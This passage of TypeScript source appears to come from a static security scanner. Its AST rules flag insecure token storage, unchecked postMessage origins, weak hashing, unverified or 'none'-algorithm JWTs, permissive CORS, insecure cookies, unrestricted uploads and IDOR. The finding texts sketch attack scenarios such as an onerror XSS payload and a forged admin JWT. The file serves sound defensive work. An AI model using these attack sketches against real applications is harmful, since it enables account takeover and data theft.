                  description: `Sensitive authentication token is persisted in ${storageObj}, making it readable by any JavaScript running on the origin.`,
                  vulnerabilityCategory: 'Insecure Client Token Storage',
                  cweId: 'CWE-922',
                  owaspCategory: 'A07:2021 Identification and Authentication Failures',
                  severity: 'Medium',
                  confidence: 'High',
                  verificationStatus: 'Strong Evidence',
                  verificationRationale: 'AST detected `setItem` persisting a token/auth identifier into browser storage.',
                  line: nodeLine(node),
                  perspectives: [
                    { perspective: 'user', categoryCode: 'UT-03', categoryName: 'Session & Identity Impersonation' },
                    { perspective: 'hacker', categoryCode: 'HT-05', categoryName: 'Browser & Client-Side Exploitation' },
                    { perspective: 'data', categoryCode: 'DT-04', categoryName: 'Unprotected Sensitive Storage Indicators' },
                  ],
                  userFriendlyExplanation:
                    'Saving login tokens inside `localStorage` makes them accessible to every script on your site—including third-party widgets or any XSS bug.',
                  technicalExplanation:
                    'Unlike `HttpOnly` cookies, `localStorage` and `sessionStorage` are directly exposed to the DOM JavaScript environment, amplifying any XSS issue into immediate account takeover.',
                  attackScenario:
                    'If an attacker achieves XSS anywhere on the domain, a one-line script reads `localStorage.getItem("auth_token")` and hijacks the user’s session.',
                  potentialImpact: 'Persistent session hijacking and unauthorized account access.',
                  recommendedRemediation:
                    'Store session credentials in `HttpOnly; Secure; SameSite=Lax` cookies set by the server, or keep short-lived tokens strictly in JS memory.',
                  verificationMethod:
                    'Inspect Application → Storage in browser DevTools to confirm no JWTs or session tokens are written to localStorage/sessionStorage.',
                  references: [
                    { standard: 'CWE', id: 'CWE-922', label: 'Insecure Storage of Sensitive Information' },
                    { standard: 'OWASP', id: 'ASVS-3.5', label: 'Token-based Session Management' },
                  ],
                  affectedComponents: ['Frontend Authentication'],
                });
              }
            }
          }

          // 3b. Cross-origin postMessage listener missing strict event.origin validation
          if (
            ((callee?.type === 'MemberExpression' && getMemberName(callee) === 'addEventListener') ||
              (callee?.type === 'Identifier' && callee.name === 'addEventListener')) &&
            args.length >= 2 &&
            getStringValue(args[0]) === 'message'
          ) {
            const handlerNode = args[1];
            // Sockets, ports and workers only talk to the script that opened them; a service worker only to its own pages.
            const target = callee?.type === 'Identifier' ? 'window' : nodeText(file.content, callee!.object as AstNode);
            const fromAnySite = /^(?:window|globalThis|top|parent)$/.test(target)
              || (target === 'self' && !/worker/i.test(file.path) && !/\b(?:skipWaiting|importScripts|WorkerGlobalScope)\b/.test(file.content));
            if (
              fromAnySite &&
              (handlerNode.type === 'ArrowFunctionExpression' || handlerNode.type === 'FunctionExpression')
            ) {
              const handlerText = nodeText(file.content, handlerNode);
              const firstParam = ((handlerNode.params as AstNode[] | undefined) || [])[0];
              const eventParamName =
                firstParam?.type === 'Identifier' && typeof firstParam.name === 'string'
                  ? firstParam.name
                  : null;
              const accessesData = eventParamName
                ? new RegExp(`\\b${eventParamName}\\.data\\b`).test(handlerText)
                : /\b(?:event|ev|evt|e|msg)\.data\b/.test(handlerText);
              const hasOriginCheck = eventParamName
                ? new RegExp(
                    `\\b${eventParamName}\\.origin\\s*(?:===|!==|==|!=)|(?:includes|has|indexOf)\\s*\\(\\s*${eventParamName}\\.origin\\s*\\)|new\\s+Set\\b[\\s\\S]{0,80}${eventParamName}\\.origin`,
                  ).test(handlerText)
                : /\b(?:event|ev|evt|e|msg)\.origin\s*(?:===|!==|==|!=)|(?:includes|has)\s*\(\s*(?:event|ev|evt|e|msg)\.origin\s*\)/.test(
                    handlerText,
                  );

              // `event.source !== parent` names the one window that may talk to this page.
              if (accessesData && !hasOriginCheck && !/\.source\s*[!=]==?/.test(handlerText)) {
                const touchesDomOrNav = /\b(?:innerHTML|outerHTML|insertAdjacentHTML|document\.write|eval|location\.href|localStorage|sessionStorage)\b/.test(
                  handlerText,
                );
                addDetection({
                  node,
                  ruleId: 'FE-POSTMESSAGE-ORIGIN',
                  vulnFamily: 'postmessage-origin',
                  sinkKey: `postmessage:origin:line:${nodeLine(node)}`,
                  title: 'Window `postMessage` Listener Processes Messages Without Verifying `event.origin`',
                  description:
                    'A browser `message` event listener reads `event.data` without validating `event.origin` against an exact trusted origin or allowlist.',
                  vulnerabilityCategory: 'Origin Validation Error (postMessage)',
                  cweId: 'CWE-346',
                  owaspCategory: 'A01:2021 Broken Access Control',
                  severity: touchesDomOrNav ? 'High' : 'Medium',
                  confidence: 'High',
                  verificationStatus: 'Strong Evidence',
                  verificationRationale:
                    'AST inspected `addEventListener("message", ...)` handler: reads `event.data` without an `event.origin` equality or allowlist check.',
                  line: nodeLine(node),
                  perspectives: getRulePerspectives('FE-POSTMESSAGE-ORIGIN', { isFrontend: true }),
                  userFriendlyExplanation:
                    'Any website on the internet can send messages to your page using `window.postMessage()`. Without checking `event.origin`, malicious sites can inject untrusted commands or HTML into your app.',
                  technicalExplanation:
                    'Failure to enforce strict `event.origin === TRUSTED_ORIGIN` (or allowlist membership) permits cross-origin message spoofing, often escalating to DOM XSS or unauthorized state mutation.',
                  attackScenario:
                    'An attacker embeds or opens your app in a popup and calls `targetWin.postMessage({ bannerHtml: "<img src=x onerror=...>" }, "*")` to execute code in your origin.',
                  potentialImpact: 'Cross-origin DOM XSS, unauthorized client state changes, or sensitive data leakage.',
                  recommendedRemediation:
                    'Immediately verify `if (event.origin !== "https://trusted.example") return;` at the start of every `message` handler, and validate `event.data` structure before rendering safely.',
                  remediationExample: {
                    beforeLabel: 'Origin-validated postMessage listener',
                    afterCode:
                      'window.addEventListener("message", (event) => {\n  if (event.origin !== "https://trusted.example") return;\n  element.textContent = String(event.data?.text || "");\n});',
                  },
                  verificationMethod:
                    'Dispatch a synthetic `MessageEvent` from an untrusted origin and verify the listener ignores it.',
                  references: [
                    { standard: 'CWE', id: 'CWE-346', label: 'Origin Validation Error' },
                    { standard: 'OWASP', id: 'A01:2021', label: 'Broken Access Control' },
                  ],
                  affectedComponents: ['Browser Cross-Origin Messaging'],
                });
              }
            }
          }

          // 4. Plaintext HTTP fetch
          if (callee?.type === 'Identifier' && callee.name === 'fetch' && args.length >= 1) {
            const urlVal = getStringValue(args[0]);
            if (urlVal && /^http:\/\/(?!localhost\b|127\.0\.0\.1\b)/i.test(urlVal)) {
              addDetection({
                node,
                ruleId: 'FE-INSECURE-HTTP-API',
                vulnFamily: 'cleartext-http-request',
                title: 'Frontend Sends API Request Over Unencrypted HTTP',
                description: `Frontend code calls "${urlVal}" over cleartext HTTP rather than HTTPS.`,
                vulnerabilityCategory: 'Cleartext Transmission of Sensitive Data',
                cweId: 'CWE-319',
                owaspCategory: 'A02:2021 Cryptographic Failures',
                severity: 'Medium',
                confidence: 'High',
                verificationStatus: 'Confirmed',
                verificationRationale: 'Confirmed literal `http://` non-localhost URL in `fetch()` call.',
                line: nodeLine(node),
                perspectives: [
                  { perspective: 'user', categoryCode: 'UT-04', categoryName: 'Privacy & Sensitive Data Exposure' },
                  { perspective: 'infrastructure', categoryCode: 'IT-05', categoryName: 'TLS & Transport Configuration Indicators' },
                  { perspective: 'data', categoryCode: 'DT-01', categoryName: 'Sensitive Data Exposure' },
                ],
                userFriendlyExplanation:
                  'Calling an API over `http://` instead of `https://` sends user data and login tokens across the internet without encryption.',
                technicalExplanation:
                  'Cleartext HTTP traffic is vulnerable to passive eavesdropping and active response tampering on untrusted networks.',
                attackScenario:
                  'An attacker on public Wi-Fi intercepts the unencrypted HTTP API response containing the user’s token and profile.',
                potentialImpact: 'Credential interception and session compromise.',
                recommendedRemediation: 'Use relative `/api/...` paths or explicit `https://` endpoints.',
                verificationMethod: 'Confirm all production network requests use HTTPS.',
                references: [{ standard: 'CWE', id: 'CWE-319', label: 'Cleartext Transmission of Sensitive Information' }],
                affectedComponents: ['Frontend API Client'],
              });
            }
          }
        }

        // 5. Code Quality & Maintainability Signals (Strictly separated from Security Findings)
        if (mode === 'frontend' || mode === 'fullstack') {
          if (node.type === 'TSAnyKeyword') {
            anyTypeCount++;
            if (anyTypeCount === 1) {
              pushQualitySignal(
                'Type Safety Erosion',
                'Explicit `any` Type Disables Static Type Checking',
                node,
                'Using `any` bypasses TypeScript’s compile-time checks, making unexpected null values and shape mismatches harder to catch early.',
                'Replace `any` with an explicit interface, type alias, or `unknown` paired with runtime narrowing.',
              );
            }
          }

          if (node.type === 'CatchClause') {
            const body = node.body as AstNode | undefined;
            const stmts = (body?.body as AstNode[] | undefined) || [];
            if (stmts.length === 0) {
              pushQualitySignal(
                'Generic Error Handling',
                'Empty Catch Block Silently Swallows Exceptions',
                node,
                'An empty `catch` block hides runtime failures and makes broken API or parsing flows invisible during debugging.',
                'Handle the error explicitly, surface user feedback, or log a structured error message.',
              );
            }
          }

          if (node.type === 'CallExpression') {
            const callee = node.callee as AstNode | undefined;
            const args = (node.arguments as AstNode[] | undefined) || [];
            if (
              callee?.type === 'MemberExpression' &&
              getMemberName(callee) === 'catch' &&
              args.length === 1 &&
              args[0].type === 'ArrowFunctionExpression' &&
              (args[0].body as AstNode | undefined)?.type === 'BlockStatement' &&
              (((args[0].body as AstNode).body as AstNode[] | undefined) || []).length === 0
            ) {
              pushQualitySignal(
                'Generic Error Handling',
                'Empty Promise `.catch(() => {})` Swallows Network Errors',
                node,
                'Swallowing promise rejections leaves the UI stuck without communicating failed requests.',
                'Capture the error in component state and render an explicit error message to the user.',
              );
            }
          }

          if (node.type === 'VariableDeclarator') {
            const id = node.id as AstNode | undefined;
            const init = node.init as AstNode | undefined;
            if (
              id?.type === 'ArrayPattern' &&
              init?.type === 'CallExpression' &&
              nodeText(file.content, init.callee as AstNode).endsWith('useState')
            ) {
              const elements = (id.elements as (AstNode | null)[] | undefined) || [];
              const first = elements[0];
              if (first?.type === 'Identifier' && typeof first.name === 'string') {
                const varName = first.name;
                const occurrences = file.content.split(new RegExp(`\\b${varName}\\b`)).length - 1;
                if (occurrences === 1) {
                  pushQualitySignal(
                    'Unused Declarations',
                    `Unused React State Variable "${varName}"`,
                    node,
                    'State declarations that are never read add maintenance noise and are a common leftover from rapid prototyping.',
                    'Remove the unused state hook or wire it to the intended UI state.',
                  );
                }
              }
            }
          }

          if (node.type === 'BlockStatement') {
            const stmts = (node.body as AstNode[] | undefined) || [];
            if (stmts.length >= 4) {
              const normalized = nodeText(file.content, node).replace(/\s+/g, ' ').trim();
              if (normalized.length > 140) {
                const prev = blockHashes.get(normalized);
                if (prev && prev.file !== file.path) {
                  pushQualitySignal(
                    'Code Duplication',
                    `Repeated Code Block Duplicated from ${prev.file}:${prev.line}`,
                    node,
                    'Identical multi-statement logic appears in multiple modules, increasing the risk of fixing a bug in one copy while missing another.',
                    'Extract the shared behavior into a single reusable utility function.',
                  );
                } else {
                  blockHashes.set(normalized, { file: file.path, line: nodeLine(node) });
                }
              }
            }
          }
        }
      }

      // =====================================================
      // BACKEND SECURITY CHECKS
      // =====================================================
      if (runBackendChecks) {
        if (node.type === 'CallExpression') {
          const callee = node.callee as AstNode | undefined;
          const args = (node.arguments as AstNode[] | undefined) || [];

          // 1. Weak password hashing (MD5 / SHA1)
          if (callee?.type === 'MemberExpression' && getMemberName(callee) === 'createHash' && args.length >= 1) {
            const algo = (getStringValue(args[0]) || '').toLowerCase();
            if (algo === 'md5' || algo === 'sha1') {
              // A digest of a file, a cache key or an ETag protects nothing: require a credential nearby.
              const nearby = file.content.split('\n').slice(Math.max(0, nodeLine(node) - 4), nodeLine(node) + 2).join(' ');
              const surrounding = nearby.toLowerCase();
              const isPasswordContext = /pass(?!ive|age|ing|ed\b|es\b)|pwd|cred/.test(surrounding);
              if (isPasswordContext || /secret|auth(?!or\b)|token|otp|signature|session.?id|reset/.test(surrounding)) addDetection({
                node,
                ruleId: 'BE-WEAK-HASH',
                vulnFamily: 'weak-password-hash',
                title: isPasswordContext
                  ? `Insecure Password Hashing Using ${algo.toUpperCase()}`
                  : `Weak Cryptographic Hash Algorithm (${algo.toUpperCase()})`,
                description: `Uses cryptographically broken ${algo.toUpperCase()} via \`crypto.createHash("${algo}")\`.`,
                vulnerabilityCategory: 'Cryptographic Weakness',
                cweId: 'CWE-916',
                owaspCategory: 'A02:2021 Cryptographic Failures',
                severity: isPasswordContext ? 'Critical' : 'Medium',
                confidence: isPasswordContext ? 'High' : 'Medium',
                verificationStatus: isPasswordContext ? 'Confirmed' : 'Needs Review',
                verificationRationale: `Confirmed \`crypto.createHash("${algo}")\` invocation in AST.`,
                line: nodeLine(node),
                perspectives: [
                  { perspective: 'user', categoryCode: 'UT-01', categoryName: 'Account & Identity Compromise' },
                  { perspective: 'hacker', categoryCode: 'HT-02', categoryName: 'Authentication & Credential Attacks' },
                  { perspective: 'hacker', categoryCode: 'HT-11', categoryName: 'Cryptographic & Secret Exploitation' },
                  { perspective: 'data', categoryCode: 'DT-04', categoryName: 'Unprotected Sensitive Storage Indicators' },
                  { perspective: 'business', categoryCode: 'BT-09', categoryName: 'Legal, Regulatory & Contractual Exposure' },
                ],
                userFriendlyExplanation:
                  'MD5 and SHA-1 are fast, outdated hash functions that can be cracked at billions of guesses per second. If your database is ever leaked, attackers can recover users’ real passwords rapidly.',
                technicalExplanation:
                  'Fast unsalted digests like MD5 lack per-user salt and memory/CPU work factors, enabling offline rainbow-table and GPU cracking.',
                attackScenario:
                  'After extracting user hashes via SQL injection or a leaked backup, an attacker cracks weak passwords in minutes using commodity GPUs.',
                potentialImpact: 'Mass account compromise and credential stuffing against users’ other services.',
                recommendedRemediation:
                  'Use a slow, salted password hashing algorithm such as Argon2id, `crypto.scrypt`, or `bcrypt` with cost factor >= 12.',
                remediationExample: {
                  beforeLabel: 'Node.js built-in scrypt password hashing',
                  afterCode:
                    'const salt = crypto.randomBytes(16).toString("hex");\nconst derived = crypto.scryptSync(password, salt, 64).toString("hex");\nconst stored = `${salt}:${derived}`;',
                },
                verificationMethod:
                  'Verify new password hashes use scrypt/bcrypt/Argon2 with unique random salts and constant-time comparison (`crypto.timingSafeEqual`).',
                references: [
                  { standard: 'CWE', id: 'CWE-916', label: 'Use of Password Hash With Insufficient Computational Effort' },
                  { standard: 'OWASP', id: 'ASVS-2.4.1', label: 'Passwords stored with approved salted adaptive hash' },
                ],
                affectedComponents: ['Authentication Service'],
              });
            }
          }

          // 2. Weak JWT verification: jwt.decode() / jws.decode()
          if (
            callee?.type === 'MemberExpression' &&
            getMemberName(callee) === 'decode' &&
            (/\b(?:jwt|jws)\b/i.test(nodeText(file.content, callee.object as AstNode)) ||
              // NestJS: what the unread signature protects is the record that is looked up or deleted next.
              (/\bjwtService$/.test(nodeText(file.content, callee.object as AstNode)) &&
                /\.(?:delete|update|find)\w*\(\s*\{/.test(file.content.slice(Number(node.start), Number(node.start) + 1500).split(/\n {0,2}\t?\}/)[0]))) &&
            !onlyPeeksAtToken(file.content, Number(node.start))
          ) {
            addDetection({
              node,
              ruleId: 'BE-JWT-DECODE-UNVERIFIED',
              vulnFamily: 'weak-jwt-verification',
              title: 'Unverified JWT Payload Trusted via jwt.decode()',
              description: '`jwt.decode()` parses a JWT without verifying its cryptographic signature or expiration.',
              vulnerabilityCategory: 'Broken Authentication',
              cweId: 'CWE-347',
              owaspCategory: 'A07:2021 Identification and Authentication Failures',
              severity: 'Critical',
              confidence: 'High',
              verificationStatus: 'Strong Evidence',
              verificationRationale:
                'AST detected `jwt.decode()` handling token material without cryptographic signature verification.',
              line: nodeLine(node),
              perspectives: [
                { perspective: 'user', categoryCode: 'UT-01', categoryName: 'Account & Identity Compromise' },
                { perspective: 'user', categoryCode: 'UT-03', categoryName: 'Session & Identity Impersonation' },
                { perspective: 'hacker', categoryCode: 'HT-02', categoryName: 'Authentication & Credential Attacks' },
                { perspective: 'business', categoryCode: 'BT-07', categoryName: 'Privileged Control & Governance Compromise' },
              ],
              userFriendlyExplanation:
                '`jwt.decode()` only reads the Base64 text inside a token without checking whether your server actually signed it. Anyone can forge a fake token claiming to be an admin.',
              technicalExplanation:
                'Base64URL-decoding a JWT payload skips HMAC/RSA/ECDSA signature validation and `exp`/`iss`/`aud` claims verification.',
              attackScenario:
                'An attacker base64-encodes `{"id":1,"role":"admin"}` as a JWT payload with a dummy signature and sends it in the `Authorization` header to impersonate any user.',
              potentialImpact: 'Complete authentication bypass and arbitrary privilege escalation.',
              recommendedRemediation:
                'Replace `jwt.decode()` with `jwt.verify(token, secret, { algorithms: ["HS256"] })` and reject requests when verification throws.',
              remediationExample: {
                beforeLabel: 'Cryptographically verified JWT check',
                afterCode:
                  'const payload = jwt.verify(rawToken, process.env.JWT_SECRET!, {\n  algorithms: ["HS256"],\n});',
              },
              verificationMethod:
                'Send a forged JWT with a modified payload or invalid signature to the endpoint and confirm it returns HTTP 401.',
              references: [
                { standard: 'CWE', id: 'CWE-347', label: 'Improper Verification of Cryptographic Signature' },
                { standard: 'OWASP', id: 'A07:2021', label: 'Identification and Authentication Failures' },
              ],
              affectedComponents: ['Authentication Middleware / Route'],
            });
          }

          // 2b. JWT verify explicitly allowing the "none" algorithm
          if (
            callee?.type === 'MemberExpression' &&
            getMemberName(callee) === 'verify' &&
            /\b(?:jwt|jws)\b/i.test(nodeText(file.content, callee.object as AstNode)) &&
            args.length >= 3
          ) {
            const optsText = nodeText(file.content, args[2]);
            if (/algorithms\s*:\s*\[[^\]]*["'`]none["'`]/i.test(optsText)) {
              addDetection({
                node,
                ruleId: 'BE-JWT-ALG-NONE',
                vulnFamily: 'weak-jwt-verification',
                title: 'JWT Verification Explicitly Permits Unsigned "none" Algorithm',
                description: '`jwt.verify()` options include `"none"` in `algorithms`, allowing forged unsigned JWTs to pass signature verification.',
                vulnerabilityCategory: 'Broken Authentication',
                cweId: 'CWE-347',
                owaspCategory: 'A07:2021 Identification and Authentication Failures',
                severity: 'Critical',
                confidence: 'High',
                verificationStatus: 'Confirmed',
                verificationRationale: 'AST confirmed `"none"` inside the `algorithms` array passed to `jwt.verify()`.',
                line: nodeLine(node),
                perspectives: getRulePerspectives('BE-JWT-ALG-NONE'),
                userFriendlyExplanation:
                  'Allowing the `"none"` algorithm tells your JWT library to accept tokens with no signature at all, letting anyone forge an admin token.',
                technicalExplanation:
                  'Permitting `"none"` in `jwt.verify()` bypasses cryptographic signature verification (RFC 7519 unsecured JWS).',
                attackScenario:
                  'An attacker sets header `{"alg":"none","typ":"JWT"}`, sets `{"role":"admin"}` in the payload, omits the signature, and gains full access.',
                potentialImpact: 'Complete authentication bypass and privilege escalation.',
                recommendedRemediation:
                  'Remove `"none"` from `algorithms` and restrict verification strictly to an approved signing algorithm such as `["RS256"]` or `["HS256"]`.',
                verificationMethod: 'Submit an unsigned `alg: "none"` JWT and confirm the endpoint rejects it with HTTP 401.',
                references: [
                  { standard: 'CWE', id: 'CWE-347', label: 'Improper Verification of Cryptographic Signature' },
                  { standard: 'OWASP', id: 'A07:2021', label: 'Identification and Authentication Failures' },
                ],
                affectedComponents: ['Authentication Middleware / JWT Verifier'],
              });
            }
          }

          // 3. Permissive CORS with wildcard (`*`) or reflected arbitrary origin (`origin: true`) + credentials
          if (callee?.type === 'Identifier' && callee.name === 'cors' && args.length >= 1) {
            // `cors(corsOptions)`: read the object the name was declared with.
            let options = args[0];
            if (options.type === 'Identifier') walkAst(ast, (n) => {
              if (n.type === 'VariableDeclarator' && (n.id as AstNode).name === args[0].name && (n.init as AstNode | undefined)?.type === 'ObjectExpression') options = n.init as AstNode;
            });
            const argText = nodeText(file.content, options);
            if (/origin\s*:\s*(?:["'`]\*["'`]|true\b)/.test(argText) && /credentials\s*:\s*true\b/.test(argText)) {
              const isReflectedTrue = /origin\s*:\s*true\b/.test(argText);
              addDetection({
                node,
                ruleId: 'BE-CORS-WILDCARD-CREDS',
                vulnFamily: 'insecure-cors',
                title: isReflectedTrue
                  ? 'Overly Permissive CORS Reflects Arbitrary Origin With Credentials'
                  : 'Overly Permissive CORS Policy With Wildcard Origin and Credentials',
                description: isReflectedTrue
                  ? 'CORS middleware sets `origin: true` together with `credentials: true`, reflecting any attacker `Origin` header with credentialed access.'
                  : 'CORS middleware allows wildcard origin `*` together with `credentials: true`.',
                vulnerabilityCategory: 'Security Misconfiguration',
                cweId: 'CWE-942',
                owaspCategory: 'A05:2021 Security Misconfiguration',
                severity: 'High',
                confidence: 'High',
                verificationStatus: 'Confirmed',
                verificationRationale: isReflectedTrue
                  ? 'Confirmed directly in `cors({ origin: true, credentials: true })` configuration.'
                  : 'Confirmed directly in `cors({ origin: "*", credentials: true })` configuration.',
                line: nodeLine(node),
                perspectives: [
                  { perspective: 'user', categoryCode: 'UT-05', categoryName: 'Unauthorised User Actions' },
                  { perspective: 'hacker', categoryCode: 'HT-12', categoryName: 'Security Misconfiguration Exploitation' },
                  { perspective: 'infrastructure', categoryCode: 'IT-02', categoryName: 'Unsafe Server Configuration Indicators' },
                  { perspective: 'business', categoryCode: 'BT-06', categoryName: 'Customer & Commercial Confidentiality' },
                ],
                userFriendlyExplanation:
                  'Allowing every website on the internet to make credentialed API calls to your backend breaks browser cross-origin protections.',
                technicalExplanation:
                  'Combining wildcard or reflected (`origin: true`) CORS policies with `credentials: true` lets malicious origins read authenticated API responses in victims’ browsers.',
                attackScenario:
                  'A malicious webpage issues `fetch("https://api.yourapp.example/profile", { credentials: "include" })` and reads the victim’s private data.',
                potentialImpact: 'Cross-origin data theft and unauthorized state-changing requests.',
                recommendedRemediation:
                  'Restrict `origin` to an explicit allowlist of trusted frontend origins loaded from configuration.',
                remediationExample: {
                  beforeLabel: 'Explicit origin allowlist',
                  afterCode: 'app.use(cors({ origin: [process.env.APP_URL!], credentials: true }));',
                },
                verificationMethod:
                  'Send a preflight `OPTIONS` request with `Origin: https://evil.example` and verify no permissive `Access-Control-Allow-Origin` header is returned.',
                references: [{ standard: 'CWE', id: 'CWE-942', label: 'Permissive Cross-domain Policy with Untrusted Domains' }],
                affectedComponents: ['Express HTTP Server'],
              });
            }
          }

          // 4. Insecure cookie flags
          if (callee?.type === 'MemberExpression' && getMemberName(callee) === 'cookie' && args.length >= 3 && !/^(?:''|""|null)$/.test(nodeText(file.content, args[1]))) {
            const optsText = nodeText(file.content, args[2]);
            if (/httpOnly\s*:\s*false/.test(optsText) || /secure\s*:\s*false/.test(optsText)) {
              addDetection({
                node,
                ruleId: 'BE-INSECURE-COOKIE',
                vulnFamily: 'insecure-cookie-flags',
                title: 'Session Cookie Issued Without HttpOnly / Secure Protections',
                description: 'Response cookie explicitly sets `httpOnly: false` or `secure: false`.',
                vulnerabilityCategory: 'Session Management Misconfiguration',
                cweId: 'CWE-614',
                owaspCategory: 'A05:2021 Security Misconfiguration',
                severity: 'Medium',
                confidence: 'High',
                verificationStatus: 'Confirmed',
                verificationRationale: 'Confirmed explicit insecure cookie attributes in `res.cookie(...)`.',
                line: nodeLine(node),
                perspectives: [
                  { perspective: 'user', categoryCode: 'UT-03', categoryName: 'Session & Identity Impersonation' },
                  { perspective: 'hacker', categoryCode: 'HT-12', categoryName: 'Security Misconfiguration Exploitation' },
                  { perspective: 'infrastructure', categoryCode: 'IT-05', categoryName: 'TLS & Transport Configuration Indicators' },
                ],
                userFriendlyExplanation:
                  'Cookies holding login sessions should have `httpOnly: true` (so JavaScript cannot steal them) and `secure: true` (so they only travel over HTTPS).',
                technicalExplanation:
                  'Disabling `HttpOnly` exposes session cookies to `document.cookie` during XSS; disabling `Secure` permits transmission over plaintext HTTP.',
                attackScenario:
                  'An XSS script or network eavesdropper extracts the session cookie and reuses it to hijack the victim’s account.',
                potentialImpact: 'Session theft and user impersonation.',
                recommendedRemediation: 'Set `{ httpOnly: true, secure: true, sameSite: "lax" }` on all session cookies.',
                verificationMethod: 'Inspect the `Set-Cookie` HTTP header and verify `HttpOnly` and `Secure` attributes.',
                references: [
                  { standard: 'CWE', id: 'CWE-614', label: 'Sensitive Cookie in HTTPS Session Without Secure Attribute' },
                  { standard: 'CWE', id: 'CWE-1004', label: 'Sensitive Cookie Without HttpOnly Flag' },
                ],
                affectedComponents: ['Session Handling'],
              });
            }
          }

          // A stored name taken from the client decides the extension the server will later serve.
          if (/(?:^|\.)diskStorage$/.test(callee ? nodeText(file.content, callee) : '') && args[0]) {
            const options = nodeText(file.content, args[0]);
            const kept = /\b(\w+)\s*=\s*[^;\n]*\boriginalname\b(?!\s*\))/.exec(options)?.[1];
            const storesClientName = new RegExp(`\\b(?:cb|callback|done)\\(\\s*null\\s*,[^)\\n]*(?:\\boriginalname\\b${kept ? `|\\b${kept}\\b` : ''})`).test(options);
            // A filter that can say no (an error or `false`) is taken as the type check.
            const filtered = /fileFilter/.test(file.content) && /\b(?:cb|callback|done)\(\s*(?:new\s+\w*(?:Error|Exception)\b|\w*(?:err|error)\w*\s*[),]|[^,()]+,\s*false\b)/i.test(file.content);
            if (storesClientName && !filtered) {
              addDetection({
                node,
                ruleId: 'BE-UNRESTRICTED-UPLOAD',
                vulnFamily: 'unrestricted-file-upload',
                title: 'Upload Stored Under the Client-Supplied File Name Without a Type Check',
                description: 'The storage `filename` callback keeps `originalname`, and no file filter rejects anything.',
                vulnerabilityCategory: 'Unrestricted File Upload',
                cweId: 'CWE-434',
                owaspCategory: 'A04:2021 Insecure Design',
                severity: 'High',
                confidence: 'High',
                verificationStatus: 'Strong Evidence',
                verificationRationale: 'AST located a `diskStorage` filename callback that returns the uploaded name.',
                line: nodeLine(node),
                perspectives: getRulePerspectives('BE-UNRESTRICTED-UPLOAD'),
                userFriendlyExplanation: 'Uploaders choose the name and type of the file your server stores.',
                technicalExplanation: 'An uploaded `.html` or `.svg` is later served as active content, and equal names overwrite each other.',
                attackScenario: 'An attacker uploads `page.html` and sends victims to it on your origin.',
                potentialImpact: 'Stored cross-site scripting and overwritten files.',
                recommendedRemediation: 'Generate the name on the server and reject types outside an allow-list.',
                verificationMethod: 'Upload an `.html` file and confirm it is refused.',
                references: [{ standard: 'CWE', id: 'CWE-434', label: 'Unrestricted Upload of File with Dangerous Type' }],
                affectedComponents: ['File Upload Endpoint'],
              });
            }
          }

          // 5. Unrestricted file upload via multer
          if (callee?.type === 'Identifier' && callee.name === 'multer') {
            const argText = args[0] ? nodeText(file.content, args[0]) : '';
            // Which types to accept is the application's choice; a missing size limit never is.
            const limited = /\blimits\b/.test(args[0]?.type === 'ObjectExpression' && !/\.\.\./.test(argText) ? argText : argText && file.content);
            if (!limited) {
              addDetection({
                node,
                ruleId: 'BE-UNRESTRICTED-UPLOAD',
                vulnFamily: 'unrestricted-file-upload',
                title: 'File Upload Handler Missing Size Limits',
                description: '`multer()` is configured without explicit `limits`.',
                vulnerabilityCategory: 'Unrestricted File Upload',
                cweId: 'CWE-434',
                owaspCategory: 'A04:2021 Insecure Design',
                severity: 'High',
                confidence: 'High',
                verificationStatus: 'Strong Evidence',
                verificationRationale: 'AST inspected `multer(...)` options and found no `limits`.',
                line: nodeLine(node),
                perspectives: [
                  { perspective: 'user', categoryCode: 'UT-08', categoryName: 'Unsafe File Interaction' },
                  { perspective: 'user', categoryCode: 'UT-09', categoryName: 'User Availability & Resource Abuse' },
                  { perspective: 'hacker', categoryCode: 'HT-07', categoryName: 'File & Path Exploitation' },
                  { perspective: 'hacker', categoryCode: 'HT-09', categoryName: 'API Abuse & Resource Exhaustion' },
                  { perspective: 'business', categoryCode: 'BT-03', categoryName: 'Operational Disruption & Service Availability' },
                ],
                userFriendlyExplanation:
                  'Your file upload endpoint accepts files of any size and any type. Attackers can upload huge files to fill your server disk or upload dangerous scripts.',
                technicalExplanation:
                  'Without `limits.fileSize` and strict MIME/magic-byte validation in `fileFilter`, multipart uploads are vulnerable to storage exhaustion and malicious file hosting.',
                attackScenario:
                  'An attacker uploads multi-gigabyte payloads concurrently to exhaust disk/memory, or uploads HTML/SVG payloads to trigger stored XSS if served statically.',
                potentialImpact: 'Service outage (DoS) and malicious file delivery.',
                recommendedRemediation:
                  'Configure `limits: { fileSize: 5 * 1024 * 1024, files: 1 }`, validate allowed MIME types/extensions in `fileFilter`, and never trust `originalname` for disk paths.',
                verificationMethod:
                  'Attempt uploading an oversized file and a disallowed `.html`/`.exe` file; verify both are rejected with HTTP 400/413.',
                references: [{ standard: 'CWE', id: 'CWE-434', label: 'Unrestricted Upload of File with Dangerous Type' }],
                affectedComponents: ['File Upload Endpoint'],
              });
            }
          }

          // 6. BOLA / IDOR on /:id route
          if (callee?.type === 'MemberExpression' && args.length >= 2) {
            const httpMethod = (getMemberName(callee) || '').toLowerCase();
            const routePath = getStringValue(args[0]);
            if (/^(get|put|patch|delete)$/.test(httpMethod) && routePath && /:[a-zA-Z0-9_]*id\b/i.test(routePath)) {
              const fullText = nodeText(file.content, node);
              const hasAuthMw = args
                .slice(1, -1)
                .some((a) => /(auth|protect|verify|guard|session|jwt|require)/i.test(nodeText(file.content, a))) || ASKS_CALLER_INLINE.test(fullText);
              const hasOwnerCheck =
                /req(?:\s+as\s+[^)]+\)?)?\??\.(?:user|session|auth)|userId|user_id|owner_id|ownerId|tenantId|tenant_id|orgId|org_id|organizationId|workspaceId|session\.user/i.test(
                  fullText,
                );
              const touchesDb = /pool\.query|db\.|prisma\.|findById|findOne|SELECT\s+/i.test(fullText);

              // `findOne({ _id }, { createdBy: false, ip: false })`: the writer took the owner out because everybody may read the rest.
              const ownerLeftOut = /\b(?:created_?by|owner(?:_?id)?|ip)['"]?\s*:\s*(?:false|0)\b|\.select\(\s*['"][^'"]*-(?:created_?by|owner)/i.test(fullText);
              const publicRead = httpMethod === 'get' && !hasAuthMw && (ownerLeftOut || /\/(?:public|products?|posts?|articles?|categories|blogs?|news|catalog|covers?|thumbnails?|avatars?)\b/i.test(routePath));
              const alreadyChecked =
                /isAdmin|\.role\b|authorize|canAccess|checkOwner|isOwner|hasPermission|ensureOwner|requireOwner/i.test(fullText);

